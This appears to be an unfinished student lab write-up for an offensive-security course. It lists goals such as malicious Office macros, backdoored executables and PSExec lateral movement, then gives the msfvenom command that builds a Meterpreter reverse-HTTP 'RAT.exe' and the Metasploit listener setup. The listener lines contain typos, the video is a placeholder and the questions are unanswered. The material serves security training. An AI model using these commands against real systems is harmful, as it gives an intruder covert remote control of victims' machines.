## Overview

After this lab I will be able to:

Create and embed malicious macros into Microsoft Office documents to deliver payloads
Backdoor legitimate Windows executables to maintain covert access
Use stolen credentials with Metasploit's PSExec module to gain remote access
Enumerate a compromised host using Meterpreter and identify valuable information for lateral movement
Establish initial access via Remote Desktop Protocol (RDP) using compromised credentials
Document each technique with screen recordings, command output, and explanations of attacker value



## Task 1


Commands:

```
# Makes the rat
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.17.36 LPORT=8008 -f exe > RAT.exe

# Sets up listener for the RAT
msfconsole -q
use exploit/multi/hadler
set paylods windows/meterpreter/reverse_http
set LHOST 10.0.17.36
set LPORT 8008
exploit -j
```

Video:
Video-Place-Holder

### Questions

**Why is the "AutoOpen" macro name significant?**


**What defensive measures can organizations implement to block macro-based attacks?**
